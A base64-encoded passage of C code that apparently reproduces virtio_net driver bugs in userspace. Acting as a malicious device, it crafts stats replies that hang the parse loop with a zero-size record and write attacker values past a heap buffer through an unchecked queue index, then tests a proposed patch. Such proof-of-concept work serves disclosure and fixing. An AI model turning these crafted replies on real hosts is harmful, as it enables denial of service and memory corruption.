Z3NvX2Rlc2NbMF07CgkJbnVtID0gQVJSQVlfU0laRSh2aXJ0bmV0X3N0YXRzX3R4X2dzb19kZXNj
KTsKCQlpZiAocmVwbHlfdHlwZSA9PSBSRVBMWV9UWF9HU08pCgkJCWdvdG8gZm91bmQ7CgkJb2Zm
c2V0ICs9IG51bTsKCX0KCWlmIChiaXRtYXAgJiBDQVBfVFhfU1BFRUQpIHsKCQlkZXNjID0gJnZp
cnRuZXRfc3RhdHNfdHhfc3BlZWRfZGVzY1swXTsKCQludW0gPSBBUlJBWV9TSVpFKHZpcnRuZXRf
c3RhdHNfdHhfc3BlZWRfZGVzYyk7CgkJaWYgKHJlcGx5X3R5cGUgPT0gUkVQTFlfVFhfU1BFRUQp
CgkJCWdvdG8gZm91bmQ7CgkJb2Zmc2V0ICs9IG51bTsKCX0KCXJldHVybjsKCmZvdW5kOgoJZm9y
IChpID0gMDsgaSA8IG51bTsgKytpKSB7ICAgICAgICAgICAgICAgICAgICAgICAvKiA6NDk4Mi00
OTg1ICovCgkJdiA9IChjb25zdCBfX2xlNjQgKikoYmFzZSArIGRlc2NbaV0ub2Zmc2V0KTsKCQlj
dHgtPmRhdGFbb2Zmc2V0ICsgaV0gPSBsZTY0X3RvX2NwdSgqdik7ICAvKiA6NDk4NCAtIHRoZSBP
T0Igd3JpdGUgKi8KCX0KfQoKLyogX192aXJ0bmV0X2dldF9od19zdGF0cyA6NDk5Ni01MDI0LCB2
ZXJiYXRpbSBsb2dpYy4KICogKHZpcnRuZXRfc2VuZF9jb21tYW5kX3JlcGx5KCkgYWxyZWFkeSBz
dWNjZWVkZWQ6IHRoZSBkZXZpY2UgZmlsbGVkCiAqICBgcmVwbHlgIHJlc19zaXplIGJ5dGVzLCBl
dmVyeSBvbmUgb2YgdGhlbSBhdHRhY2tlci1jb250cm9sbGVkLikgKi8Kc3RhdGljIGludCBfX3Zp
cnRuZXRfZ2V0X2h3X3N0YXRzKHN0cnVjdCB2aXJ0bmV0X2luZm8gKnZpLAoJCQkJICBzdHJ1Y3Qg
dmlydG5ldF9zdGF0c19jdHggKmN0eCwKCQkJCSAgdm9pZCAqcmVwbHksIGludCByZXNfc2l6ZSkK
ewoJc3RydWN0IHZpcnRpb19uZXRfc3RhdHNfcmVwbHlfaGRyICpoZHI7Cgl2b2lkICpwOwoJdTMy
IHFpZDsKCglmb3IgKHAgPSByZXBseTsgcCAtIHJlcGx5IDwgcmVzX3NpemU7IHAgKz0gbGUxNl90
b19jcHUoaGRyLT5zaXplKSkgeyAgIC8qIDo1MDE3ICovCgkJZ19pdGVycysrOwoJCWhkciA9IHA7
CgkJcWlkID0gbGUxNl90b19jcHUoaGRyLT52cV9pbmRleCk7ICAgICAgICAgICAgICAgICAgICAg
ICAgICAgICAgLyogOjUwMTkgKi8KCQl2aXJ0bmV0X2ZpbGxfc3RhdHModmksIHFpZCwgY3R4LCBw
LCBmYWxzZSwgaGRyLT50eXBlKTsgICAgICAgICAvKiA6NTAyMCAqLwoJfQoKCXJldHVybiAwOwp9
CgovKiBwYXJzZSBsb29wIHdpdGggdGhlIHByb3Bvc2VkIGZpeCBhcHBsaWVkOyB2YWxpZGF0ZXMg
dGhlIHBhdGNoLiAqLwpzdGF0aWMgaW50IF9fdmlydG5ldF9nZXRfaHdfc3RhdHNfZml4ZWQoc3Ry
dWN0IHZpcnRuZXRfaW5mbyAqdmksCgkJCQkJc3RydWN0IHZpcnRuZXRfc3RhdHNfY3R4ICpjdHgs
CgkJCQkJdm9pZCAqcmVwbHksIGludCByZXNfc2l6ZSkKewoJc3RydWN0IHZpcnRpb19uZXRfc3Rh
dHNfcmVwbHlfaGRyICpoZHI7Cgl2b2lkICpwOwoJdW5zaWduZWQgaW50IHNpemU7Cgl1MzIgcWlk
OwoKCWZvciAocCA9IHJlcGx5OyBwIC0gcmVwbHkgPCByZXNfc2l6ZTsgcCArPSBsZTE2X3RvX2Nw
dShoZHItPnNpemUpKSB7CgkJaGRyID0gcDsKCgkJLyogcGF0Y2ggMS8yOiByZWNvcmQgbXVzdCBm
aXQgaW4gdGhlIHJlcGx5IGJ1ZmZlciwgYW5kIHRoZQoJCSAqIHN0cmlkZSBtdXN0IGNvdmVyIGF0
IGxlYXN0IHRoZSBoZWFkZXIgKi8KCQlpZiAoKHNpemVfdCkocmVzX3NpemUgLSAocCAtIHJlcGx5
KSkgPCBzaXplb2YoKmhkcikpCgkJCWJyZWFrOwoKCQlzaXplID0gbGUxNl90b19jcHUoaGRyLT5z
aXplKTsKCQlpZiAoc2l6ZSA8IHNpemVvZigqaGRyKSB8fAoJCSAgICAoc2l6ZV90KShwIC0gcmVw
bHkpICsgc2l6ZSA+IChzaXplX3QpcmVzX3NpemUpCgkJCWJyZWFrOwoKCQlxaWQgPSBsZTE2X3Rv
X2NwdShoZHItPnZxX2luZGV4KTsKCgkJLyogcGF0Y2ggMi8yOiBvbmx5IHZxcyB3ZSBhY3R1YWxs
eSBhc2tlZCBzdGF0cyBmb3IgKi8KCQlpZiAocWlkID49IHZpLT5jdXJyX3F1ZXVlX3BhaXJzICog
MiAmJgoJCSAgICAhKGN0eC0+Yml0bWFwW1ZJUlRORVRfUV9UWVBFX0NRXSAmJgoJCSAgICAgIHFp
ZCA9PSB2aS0+bWF4X3F1ZXVlX3BhaXJzICogMikpCgkJCWJyZWFrOwoKCQl2aXJ0bmV0X2ZpbGxf
c3RhdHModmksIHFpZCwgY3R4LCBwLCBmYWxzZSwgaGRyLT50eXBlKTsKCX0KCglyZXR1cm4gMDsK
fQoKLyogcmVzX3NpemUgY29tcHV0YXRpb24gb2YgdmlydG5ldF9nZXRfaHdfc3RhdHMgOjUwNDUt
NTA5OSAocWlkID09IC0xIGNhc2UpICovCnN0YXRpYyBpbnQgZHJpdmVyX3Jlc19zaXplKHN0cnVj
dCB2aXJ0bmV0X2luZm8gKnZpLCBzdHJ1Y3QgdmlydG5ldF9zdGF0c19jdHggKmN0eCkKewoJaW50
IGksIHJlc19zaXplID0gMCwgcXR5cGU7CgoJZm9yIChpID0gMDsgaSA8IChpbnQpKHZpLT5jdXJy
X3F1ZXVlX3BhaXJzICogMik7ICsraSkgewoJCXF0eXBlID0gdnFfdHlwZSh2aSwgaSk7CgkJaWYg
KGN0eC0+Yml0bWFwW3F0eXBlXSkKCQkJcmVzX3NpemUgKz0gY3R4LT5zaXplW3F0eXBlXTsKCX0K
CWlmIChjdHgtPmJpdG1hcFtWSVJUTkVUX1FfVFlQRV9DUV0pCgkJcmVzX3NpemUgKz0gY3R4LT5z
aXplW1ZJUlRORVRfUV9UWVBFX0NRXTsKCXJldHVybiByZXNfc2l6ZTsKfQoKLyogZ2V0X3NzZXRf
Y291bnQgOjUxMzAtNTE0NyBzaXplIG9mIHRoZSB2aWN0aW0gYnVmZmVyICovCnN0YXRpYyB1bnNp
Z25lZCBsb25nIGRyaXZlcl9zc2V0X2NvdW50KHN0cnVjdCB2aXJ0bmV0X2luZm8gKnZpLCBzdHJ1
Y3QgdmlydG5ldF9zdGF0c19jdHggKmN0eCkKewoJdW5zaWduZWQgbG9uZyBwYWlyX2NvdW50ID0g
Y3R4LT5kZXNjX251bVtWSVJUTkVUX1FfVFlQRV9SWF0gKyBjdHgtPmRlc2NfbnVtW1ZJUlRORVRf
UV9UWVBFX1RYXTsKCglyZXR1cm4gcGFpcl9jb3VudCArIGN0eC0+ZGVzY19udW1bVklSVE5FVF9R
X1RZUEVfQ1FdICsgdmktPmN1cnJfcXVldWVfcGFpcnMgKiBwYWlyX2NvdW50Owp9CgovKiAtLS0t
ICJkZXZpY2UiIChhdHRhY2tlcikgc2lkZSAtLS0tICovCnN0YXRpYyB1OCAqcHV0X3JlY29yZCh1
OCAqcCwgdTggdHlwZSwgdTE2IHNpemUsIHUxNiB2cV9pbmRleCwgY29uc3QgdTY0ICp2YWxzLCBp
bnQgbnZhbHMpCnsKCXN0cnVjdCB2aXJ0aW9fbmV0X3N0YXRzX3JlcGx5X2hkciAqaCA9IChzdHJ1
Y3QgdmlydGlvX25ldF9zdGF0c19yZXBseV9oZHIgKilwOwoKCWgtPnR5cGUgPSB0eXBlOwoJaC0+
cmVzZXJ2ZWQgPSAwOwoJaC0+c2l6ZSA9IGNwdV90b19sZTE2KHNpemUpOwoJaC0+dnFfaW5kZXgg
PSBjcHVfdG9fbGUxNih2cV9pbmRleCk7CgloLT5fcmVzMSA9IDA7Cglmb3IgKGludCBpID0gMDsg
aSA8IG52YWxzICYmIDggKyA4ICogKGkgKyAxKSA8PSBzaXplOyArK2kpIHsKCQlfX2xlNjQgeCA9
IGh0b2xlNjQodmFsc1tpXSk7CgkJbWVtY3B5KHAgKyA4ICsgOCAqIGksICZ4LCA4KTsKCX0KCXJl
dHVybiBwICsgc2l6ZTsKfQoKc3RhdGljIHZvaWQgb25fYWxhcm0oaW50IHNpZykKewoJY2hhciBi
dWZbMTYwXTsKCSh2b2lkKXNpZzsKCWludCBuID0gc25wcmludGYoYnVmLCBzaXplb2YoYnVmKSwK
CQkJICJbIV0gU1RJTEwgSU5TSURFIFRIRSBQQVJTRSBMT09QIGFmdGVyIDJzOiAlbGx1IGl0ZXJh
dGlvbnMsICIKCQkJICJwIG5ldmVyIGFkdmFuY2VkIChyZWNvcmQgc2l6ZSA9PSAwKVxuIiwgZ19p
dGVycyk7Cgl3cml0ZSgyLCBidWYsIChzaXplX3Qpbik7CglfZXhpdCg0Mik7Cn0KCnN0YXRpYyB2
b2lkIGhlYWRlcihzdHJ1Y3QgdmlydG5ldF9pbmZvICp2aSwgc3RydWN0IHZpcnRuZXRfc3RhdHNf
Y3R4ICpjdHgsCgkJICAgdW5zaWduZWQgbG9uZyBzc2V0LCBpbnQgcmVzX3NpemUpCnsKCXByaW50
ZigiWypdIGRyaXZlciBjb25maWc6IGN1cnJfcXVldWVfcGFpcnM9JXUgbWF4X3F1ZXVlX3BhaXJz
PSV1IGNhcD0weCVsbHhcbiIsCgkgICAgICAgdmktPmN1cnJfcXVldWVfcGFpcnMsIHZpLT5tYXhf
cXVldWVfcGFpcnMsCgkgICAgICAgKHVuc2lnbmVkIGxvbmcgbG9uZyl2aS0+ZGV2aWNlX3N0YXRz
X2NhcCk7CglwcmludGYoIlsqXSBkZXNjX251bTogbnVtX3J4PSV1IG51bV90eD0ldSBudW1fY3E9
JXVcbiIsCgkgICAgICAgY3R4LT5kZXNjX251bVswXSwgY3R4LT5kZXNjX251bVsxXSwgY3R4LT5k
ZXNjX251bVsyXSk7CglwcmludGYoIlsqXSB2aWN0aW0gb3V0cHV0IGJ1ZmZlciAoZXRodG9vbCk6
ICVsdSB1NjQgPSAlbHUgYnl0ZXNcbiIsCgkgICAgICAgc3NldCwgOCAqIHNzZXQpOwoJcHJpbnRm
KCJbKl0gcmVwbHkgYnVmZmVyIHJlc19zaXplIChkcml2ZXIga21hbGxvYywgZGV2aWNlIGZpbGxz
KTogJWQgYnl0ZXNcbiIsCgkgICAgICAgcmVzX3NpemUpOwp9CgppbnQgbWFpbihpbnQgYXJnYywg
Y2hhciAqKmFyZ3YpCnsKCWNvbnN0IGNoYXIgKm1vZGUgPSBhcmdjID4gMSA/IGFyZ3ZbMV0gOiAi
YmVuaWduIjsKCXN0cnVjdCB2aXJ0bmV0X2luZm8gdmkgPSB7IC5jdXJyX3F1ZXVlX3BhaXJzID0g
MiwgLm1heF9xdWV1ZV9wYWlycyA9IDIsIC5kZXZpY2Vfc3RhdHNfY2FwID0gQ0FQX0FMTCB9OwoJ
c3RydWN0IHZpcnRuZXRfc3RhdHNfY3R4IGN0eDsKCXVuc2lnbmVkIGxvbmcgc3NldCwgaTsKCXVu
c2lnbmVkIGNoYXIgKnJlcGx5OwoJdTY0ICpkYXRhOwoJaW50IHJlc19zaXplOwoKCWlmIChhcmdj
ID4gMikKCQl2aS5jdXJyX3F1ZXVlX3BhaXJzID0gKHVuc2lnbmVkKWF0b2koYXJndlsyXSk7CgoJ
c2V0dmJ1ZihzdGRvdXQsIE5VTEwsIF9JT05CRiwgMCk7ICAgLyogc3Vydml2ZSBBU2FuIGFib3J0
cyBtaWQtb3V0cHV0ICovCgoJdmlydG5ldF9zdGF0c19jdHhfaW5pdCgmdmksICZjdHgsIE5VTEwp
OwoJc3NldCAgICAgPSBkcml2ZXJfc3NldF9jb3VudCgmdmksICZjdHgpOwoJcmVzX3NpemUgPSBk
cml2ZXJfcmVzX3NpemUoJnZpLCAmY3R4KTsKCglkYXRhICA9IGNhbGxvYyhzc2V0LCBzaXplb2Yo
dTY0KSk7CglyZXBseSA9IG1hbGxvYygoc2l6ZV90KXJlc19zaXplKTsKCWlmICghZGF0YSB8fCAh
cmVwbHkpIHsKCQlmcHJpbnRmKHN0ZGVyciwgImFsbG9jIGZhaWxlZFxuIik7CgkJcmV0dXJuIDE7
Cgl9CgltZW1zZXQocmVwbHksIDAsIChzaXplX3QpcmVzX3NpemUpOwoJY3R4LmRhdGEgPSBkYXRh
OyAgIC8qIHZpcnRuZXRfZ2V0X2V0aHRvb2xfc3RhdHMoKTo1MTU3IHBhc3NlcyB0aGUgcmVhbCBi
dWZmZXIgKi8KCgloZWFkZXIoJnZpLCAmY3R4LCBzc2V0LCByZXNfc2l6ZSk7CgoJdTggKnAgPSBy
ZXBseTsKCXU2NCB2MVs0XSA9IHsgMTAwLCAyMDAsIDMwMCwgNDAwIH07CgoJaWYgKCFzdHJjbXAo
bW9kZSwgImJlbmlnbiIpKSB7CgkJLyogd2VsbC1iZWhhdmVkIGRldmljZTogb25lIGNvcnJlY3Rs
eS1zaXplZCByZWNvcmQgcGVyIHJlcXVlc3RlZCB2cSAqLwoJCWZvciAoaSA9IDA7IGkgPCB2aS5j
dXJyX3F1ZXVlX3BhaXJzICogMjsgKytpKSB7CgkJCWlmICh2cV90eXBlKCZ2aSwgKGludClpKSA9
PSBWSVJUTkVUX1FfVFlQRV9SWCkgewoJCQkJcCA9IHB1dF9yZWNvcmQocCwgUkVQTFlfUlhfQkFT
SUMsIDQwLCAodTE2KWksIHYxLCA0KTsKCQkJCXAgPSBwdXRfcmVjb3JkKHAsIFJFUExZX1JYX0NT
VU0sICAxNiwgKHUxNilpLCB2MSwgMSk7CgkJCQlwID0gcHV0X3JlY29yZChwLCBSRVBMWV9SWF9T
UEVFRCwgMTYsICh1MTYpaSwgdjEsIDEpOwoJCQl9IGVsc2UgewoJCQkJcCA9IHB1dF9yZWNvcmQo
cCwgUkVQTFlfVFhfQkFTSUMsIDQwLCAodTE2KWksIHYxLCA0KTsKCQkJCXAgPSBwdXRfcmVjb3Jk
KHAsIFJFUExZX1RYX0dTTywgICAyNCwgKHUxNilpLCB2MSwgMik7CgkJCQlwID0gcHV0X3JlY29y
ZChwLCBSRVBMWV9UWF9TUEVFRCwgMTYsICh1MTYpaSwgdjEsIDEpOwoJCQl9CgkJfQoJCWlmIChj
dHguYml0bWFwW1ZJUlRORVRfUV9UWVBFX0NRXSkKCQkJcCA9IHB1dF9yZWNvcmQocCwgUkVQTFlf
Q1ZRLCAyNCwgKHUxNikodmkubWF4X3F1ZXVlX3BhaXJzICogMiksIHYxLCAyKTsKCQlwcmludGYo
IlsqXSBkZXZpY2UgcmVwbHk6ICV0ZCBieXRlcyBvZiB2YWxpZCByZWNvcmRzIChtYXRjaGVzIHJl
c19zaXplKVxuIiwgcCAtIHJlcGx5KTsKCgkJX192aXJ0bmV0X2dldF9od19zdGF0cygmdmksICZj
dHgsIHJlcGx5LCByZXNfc2l6ZSk7CgoJCWlmIChkYXRhWzMxXSAhPSAxMDAgfHwgZGF0YVszMl0g
IT0gMjAwKSB7CgkJCXByaW50ZigiW0ZBSUxdIGJlbmlnbiBwYXJzZSBjb3JydXB0ZWRcbiIpOwoJ
CQlyZXR1cm4gMTsKCQl9CgkJcHJpbnRmKCJbUEFTU10gYmVuaWduIHJlcGx5IHBhcnNlZCwgdmFs
dWVzIHJvdW5kLXRyaXAgKHJ4X3BhY2tldHMgcTAgPSAlbGx1KSwgIgoJCSAgICAgICAiYWxsIHdy
aXRlcyBpbiBib3VuZHNcbiIsICh1bnNpZ25lZCBsb25nIGxvbmcpZGF0YVszMV0pOwoKCX0gZWxz
ZSBpZiAoIXN0cmNtcChtb2RlLCAiZG9zIikpIHsKCQkvKiBpc3N1ZSAxOiBoZHItPnNpemUgaXMg
dGhlIHN0cmlkZSBzaXplID09IDAgbmV2ZXIgYWR2YW5jZXMgcCAqLwoJCXByaW50ZigiWypdIGRl
dmljZSByZXBseTogT05FIHJlY29yZCwgc2l6ZSA9PSAwLCB2cV9pbmRleD0wLCB0eXBlPVJYX0JB
U0lDXG4iKTsKCQlwID0gcHV0X3JlY29yZChwLCBSRVBMWV9SWF9CQVNJQywgMCwgMCwgTlVMTCwg
MCk7CgkJcHJpbnRmKCJbKl0gZHJpdmVyIHBhcnNlIGxvb3AgdmlydGlvX25ldC5jOjUwMTc6IGZv
ciAocCA9IHJlcGx5OyBwIC0gcmVwbHkgPCByZXNfc2l6ZTsgcCArPSBoZHItPnNpemUpXG4iKTsK
CgkJc2lnbmFsKFNJR0FMUk0sIG9uX2FsYXJtKTsKCQlhbGFybSgyKTsKCQlfX3ZpcnRuZXRfZ2V0
X2h3X3N0YXRzKCZ2aSwgJmN0eCwgcmVwbHksIHJlc19zaXplKTsKCQlwcmludGYoIltGQUlMXSBs
b29wIHJldHVybmVkPyEgKHNob3VsZCBub3QgaGFwcGVuKVxuIik7CgoJfSBlbHNlIGlmICghc3Ry
Y21wKG1vZGUsICJvb2IiKSB8fCAhc3RyY21wKG1vZGUsICJvb2ItbWF4IikpIHsKCQkvKiBpc3N1
ZSAzOiB2cV9pbmRleCBub3Qgd2hpdGVsaXN0ZWQ7IGZpbGxfc3RhdHMgYWRkcyBudW1fdHggKiAo
cWlkIC8gMikgKi8KCQl1MzIgYXR0YWNrX3FpZDsKCQljb25zdCBzdHJ1Y3QgdmlydG5ldF9zdGF0
X2Rlc2MgKmRlc2MgPSAmdmlydG5ldF9zdGF0c190eF9iYXNpY19kZXNjWzBdOwoJCXU4ICBydHlw
ZSA9IFJFUExZX1RYX0JBU0lDOwoJCWludCBudmFscyA9IDQ7CgoJCWlmICghc3RyY21wKG1vZGUs
ICJvb2IiKSkgewoJCQkvKiBsYW5kIGEgZmV3IHU2NCBwYXN0IHRoZSBlbmQ6IGNsZWFuIEFTYW4g
aGVhcC1idWZmZXItb3ZlcmZsb3cgKi8KCQkJdTMyIFAgPSAodTMyKShjdHguZGVzY19udW1bMF0g
KyBjdHguZGVzY19udW1bMV0pICsgY3R4LmRlc2NfbnVtWzJdCgkJCQkrIGN0eC5kZXNjX251bVsw
XSAqIHZpLmN1cnJfcXVldWVfcGFpcnMgKyA0IC8qIHNxX3N0YXRzX2Rlc2MgKi87CgkJCXUzMiBr
ID0gKHNzZXQgKyAxIC0gUCArIDEwKSAvIDExOyAgIC8qIGNlaWwoKHNzZXQrMS1QKS9udW1fdHgp
ICovCgkJCWF0dGFja19xaWQgPSAyICogayArIDE7CgkJfSBlbHNlIHsKCQkJLyogbWF4aW11bSBy
ZWFjaDogZXZlbiBxaWQgLT4gUlggYnJhbmNoLCBxaWQvMiA9IDMyNzY3ICovCgkJCWF0dGFja19x
aWQgPSAweGZmZmU7CgkJCXJ0eXBlID0gUkVQTFlfUlhfQkFTSUM7CgkJCWRlc2MgID0gJnZpcnRu
ZXRfc3RhdHNfcnhfYmFzaWNfZGVzY1swXTsKCQl9CgoJCS8qIGZpcnN0IHdyaXRlIG9mZnNldCwg
Y29tcHV0ZWQgZXhhY3RseSBhcyBmaWxsX3N0YXRzIGRvZXMgKi8KCQl1NjQgb2ZmID0gY3R4LmRl
c2NfbnVtWzBdICsgY3R4LmRlc2NfbnVtWzFdOwoJCWlmICh2cV90eXBlKCZ2aSwgKGludClhdHRh
Y2tfcWlkKSA9PSBWSVJUTkVUX1FfVFlQRV9UWCkKCQkJb2ZmICs9IGN0eC5kZXNjX251bVsyXSAr
IGN0eC5kZXNjX251bVswXSAqIHZpLmN1cnJfcXVldWVfcGFpcnMKCQkJICAgICAgICsgY3R4LmRl
c2NfbnVtWzFdICogKGF0dGFja19xaWQgLyAyKSArIDQ7CgkJZWxzZQoJCQlvZmYgKz0gY3R4LmRl
c2NfbnVtWzJdICsgY3R4LmRlc2NfbnVtWzBdICogKGF0dGFja19xaWQgLyAyKSArIDY7CgoJCXU2
NCB2YWxbNF0gPSB7IDB4NDE0MTQxNDE0MTQxNDE0MVVMTCwgMHg0MTQxNDE0MTQxNDE0MTQxVUxM
LAoJCQkgICAgICAgMHg0MTQxNDE0MTQxNDE0MTQxVUxMLCAweDQxNDE0MTQxNDE0MTQxNDFVTEwg
fTsKCQlwcmludGYoIlsqXSBhdHRhY2tlciByZWNvcmQ6IHZxX2luZGV4PTB4JTA0eCAoJXMpLCB0
eXBlPSVzXG4iLAoJCSAgICAgICBhdHRhY2tfcWlkLAoJCSAgICAgICB2cV90eXBlKCZ2aSwgKGlu
dClhdHRhY2tfcWlkKSA9PSBWSVJUTkVUX1FfVFlQRV9UWCA/ICJvZGQgLT4gVFgiIDogImV2ZW4g
LT4gUlgiLAoJCSAgICAgICBydHlwZSA9PSBSRVBMWV9UWF9CQVNJQyA/ICJUWF9CQVNJQyIgOiAi
UlhfQkFTSUMiKTsKCQlwcmludGYoIlsqXSBmaWxsX3N0YXRzIG9mZnNldCA9ICVsbHUgKHU2NCBp
bmRleCkgPSBieXRlICVsbHVcbiIsIG9mZiwgOCAqIG9mZik7CgkJcHJpbnRmKCJbKl0gYnVmZmVy
IGlzICVsdSBieXRlcyAtPiBmaXJzdCB3cml0ZSBpcyAlK2xsZCBieXRlcyBwYXN0IHRoZSBlbmQs
ICIKCQkgICAgICAgInZhbHVlID0gMHg0MTQxNDE0MTQxNDE0MTQxXG4iLAoJCSAgICAgICA4ICog
c3NldCwgKGxvbmcgbG9uZykoOCAqIG9mZikgLSAobG9uZyBsb25nKSg4ICogc3NldCkpOwoJCXAg
PSBwdXRfcmVjb3JkKHAsIHJ0eXBlLCA0MCwgKHUxNilhdHRhY2tfcWlkLCB2YWwsIDQpOwoJCSh2
b2lkKWRlc2M7ICh2b2lkKW52YWxzOwoKCQkvKiBwYWQgdGhlIHJlc3Qgb2YgdGhlIHJlcGx5IHNv
IHRoZSAobm9uLUFTYW4pIGxvb3Agc3RpbGwgdGVybWluYXRlcyAqLwoJCXU2NCB2dls0XSA9IHsg
MSwgMiwgMywgNCB9OwoJCXUzMiByeF91c2VkID0gKHUzMikocCAtIHJlcGx5KTsKCQkodm9pZCly
eF91c2VkOwoJCXdoaWxlIChwIC0gcmVwbHkgKyA3MiA8PSByZXNfc2l6ZSkgewoJCQl1MTYgcSA9
ICh1MTYpKChwIC0gcmVwbHkpICUgNCk7CgkJCXAgPSBwdXRfcmVjb3JkKHAsIFJFUExZX1JYX0JB
U0lDLCA0MCwgcSwgdnYsIDQpOwoJCQlwID0gcHV0X3JlY29yZChwLCBSRVBMWV9SWF9DU1VNLCAx
NiwgcSwgdnYsIDEpOwoJCQlwID0gcHV0X3JlY29yZChwLCBSRVBMWV9SWF9TUEVFRCwgMTYsIHEs
IHZ2LCAxKTsKCQl9CgkJd2hpbGUgKHAgLSByZXBseSArIDgwIDw9IHJlc19zaXplKSB7CgkJCXUx
NiBxID0gKHUxNikoKHAgLSByZXBseSkgJSA0KTsKCQkJcCA9IHB1dF9yZWNvcmQocCwgUkVQTFlf
VFhfQkFTSUMsIDQwLCBxLCB2diwgNCk7CgkJCXAgPSBwdXRfcmVjb3JkKHAsIFJFUExZX1RYX0dT
TywgMjQsIHEsIHZ2LCAyKTsKCQkJcCA9IHB1dF9yZWNvcmQocCwgUkVQTFlfVFhfU1BFRUQsIDE2
LCBxLCB2diwgMSk7CgkJfQoJCXdoaWxlIChwIC0gcmVwbHkgKyA0MCA8PSByZXNfc2l6ZSkKCQkJ
cCA9IHB1dF9yZWNvcmQocCwgUkVQTFlfUlhfQkFTSUMsIDQwLCAwLCB2diwgNCk7CgkJd2hpbGUg
KHAgLSByZXBseSArIDE2IDw9IHJlc19zaXplKQoJCQlwID0gcHV0X3JlY29yZChwLCBSRVBMWV9S
WF9DU1VNLCAxNiwgMCwgdnYsIDEpOwoJCXdoaWxlIChwIC0gcmVwbHkgPCAoc2l6ZV90KXJlc19z
aXplKQoJCQlwID0gcHV0X3JlY29yZChwLCAwLCAodTE2KShyZXNfc2l6ZSAtIChwIC0gcmVwbHkp
KSwgMCwgTlVMTCwgMCk7IC8qIHR5cGUgMDogcGFyc2Ugc2tpcHMgKi8KCgkJcHJpbnRmKCJbKl0g
aGFuZGluZyBhdHRhY2tlciByZXBseSB0byB0aGUgdW52YWxpZGF0ZWQgcGFyc2UgbG9vcC4uLlxu
Iik7CgkJX192aXJ0bmV0X2dldF9od19zdGF0cygmdmksICZjdHgsIHJlcGx5LCByZXNfc2l6ZSk7
CgkJcHJpbnRmKCJbRkFJTF0gbm8gc2FuaXRpemVyPyB0aGUgd3JpdGVzIGFib3ZlIGNvcnJ1cHRl
ZCB0aGUgaGVhcCBzaWxlbnRseVxuIik7CgoJfSBlbHNlIGlmICghc3RyY21wKG1vZGUsICJmaXhl
ZCIpKSB7CgkJLyogdGhlIHBhdGNoZWQgcGFyc2UgbG9vcCB2cy4gYWxsIHRocmVlIGF0dGFjayBy
ZXBsaWVzICovCgkJcHJpbnRmKCJbKl0gcGF0Y2hlZCBwYXJzZSBsb29wXG4iKTsKCgkJLyogKDEp
IGJlbmlnbiByZXBseSBtdXN0IHN0aWxsIHBhcnNlICovCgkJcCA9IHJlcGx5OwoJCWZvciAoaSA9
IDA7IGkgPCB2aS5jdXJyX3F1ZXVlX3BhaXJzICogMjsgKytpKSB7CgkJCWlmICh2cV90eXBlKCZ2
aSwgKGludClpKSA9PSBWSVJUTkVUX1FfVFlQRV9SWCkgewoJCQkJcCA9IHB1dF9yZWNvcmQocCwg
UkVQTFlfUlhfQkFTSUMsIDQwLCAodTE2KWksIHYxLCA0KTsKCQkJCXAgPSBwdXRfcmVjb3JkKHAs
IFJFUExZX1JYX0NTVU0sICAxNiwgKHUxNilpLCB2MSwgMSk7CgkJCQlwID0gcHV0X3JlY29yZChw
LCBSRVBMWV9SWF9TUEVFRCwgMTYsICh1MTYpaSwgdjEsIDEpOwoJCQl9IGVsc2UgewoJCQkJcCA9
IHB1dF9yZWNvcmQocCwgUkVQTFlfVFhfQkFTSUMsIDQwLCAodTE2KWksIHYxLCA0KTsKCQkJCXAg
PSBwdXRfcmVjb3JkKHAsIFJFUExZX1RYX0dTTywgICAyNCwgKHUxNilpLCB2MSwgMik7CgkJCQlw
ID0gcHV0X3JlY29yZChwLCBSRVBMWV9UWF9TUEVFRCwgMTYsICh1MTYpaSwgdjEsIDEpOwoJCQl9
CgkJfQoJCWlmIChjdHguYml0bWFwW1ZJUlRORVRfUV9UWVBFX0NRXSkKCQkJcCA9IHB1dF9yZWNv
cmQocCwgUkVQTFlfQ1ZRLCAyNCwgKHUxNikodmkubWF4X3F1ZXVlX3BhaXJzICogMiksIHYxLCAy
KTsKCQlfX3ZpcnRuZXRfZ2V0X2h3X3N0YXRzX2ZpeGVkKCZ2aSwgJmN0eCwgcmVwbHksIHJlc19z
aXplKTsKCQlpZiAoZGF0YVszMV0gIT0gMTAwKSB7CgkJCXByaW50ZigiW0ZBSUxdIGZpeGVkIHBh
cnNlciBicm9rZSB0aGUgYmVuaWduIHBhdGhcbiIpOwoJCQlyZXR1cm4gMTsKCQl9CgkJcHJpbnRm
KCJbUEFTU10gcGF0Y2hlZCBwYXJzZXI6IGJlbmlnbiByZXBseSBzdGlsbCBwYXJzZWQgKHJ4X3Bh
Y2tldHMgcTAgPSAlbGx1KVxuIiwKCQkgICAgICAgKHVuc2lnbmVkIGxvbmcgbG9uZylkYXRhWzMx
XSk7CgoJCS8qICgyKSBzaXplID09IDAgcmVjb3JkIG11c3QgdGVybWluYXRlIHRoZSBsb29wIGlt
bWVkaWF0ZWx5ICovCgkJbWVtc2V0KHJlcGx5LCAwLCAoc2l6ZV90KXJlc19zaXplKTsKCQlwdXRf
cmVjb3JkKHJlcGx5LCBSRVBMWV9SWF9CQVNJQywgMCwgMCwgTlVMTCwgMCk7CgkJX192aXJ0bmV0
X2dldF9od19zdGF0c19maXhlZCgmdmksICZjdHgsIHJlcGx5LCByZXNfc2l6ZSk7CgkJcHJpbnRm
KCJbUEFTU10gcGF0Y2hlZCBwYXJzZXI6IHNpemU9PTAgcmVjb3JkIHJlamVjdGVkLCBsb29wIHRl
cm1pbmF0ZWQgKG5vIHNwaW4pXG4iKTsKCgkJLyogKDMpIG91dC1vZi1yYW5nZSB2cV9pbmRleCBt
dXN0IGJlIGlnbm9yZWQgLT4gbm8gT09CIHdyaXRlLgoJCSAqIGF0dGFjayBxaWQ9NSBpcyB0aGUg
ZXhhY3QgcmVwbHkgb2YgQ0FTRSAyICh2dWxuZXJhYmxlIHBhcnNlcgoJCSAqIHdyaXRlcyBhdCB1
NjQgaW5kZXggNzUsIGkuZS4gKzMyIGJ5dGVzIHBhc3QgdGhlIGJ1ZmZlcikuCgkJICogRmlsbCB0
aGUgb3V0cHV0IGJ1ZmZlciB3aXRoIGEgc2VudGluZWwgZmlyc3Q6IHRoZSBwYXRjaGVkCgkJICog
cGFyc2VyIG11c3QgbGVhdmUgZXZlcnkgaW4tYm91bmRzIGVudHJ5IHVudG91Y2hlZC4gKi8KCQlt
ZW1zZXQocmVwbHksIDAsIChzaXplX3QpcmVzX3NpemUpOwoJCXsKCQkJdTY0IHZhbFs0XSA9IHsg
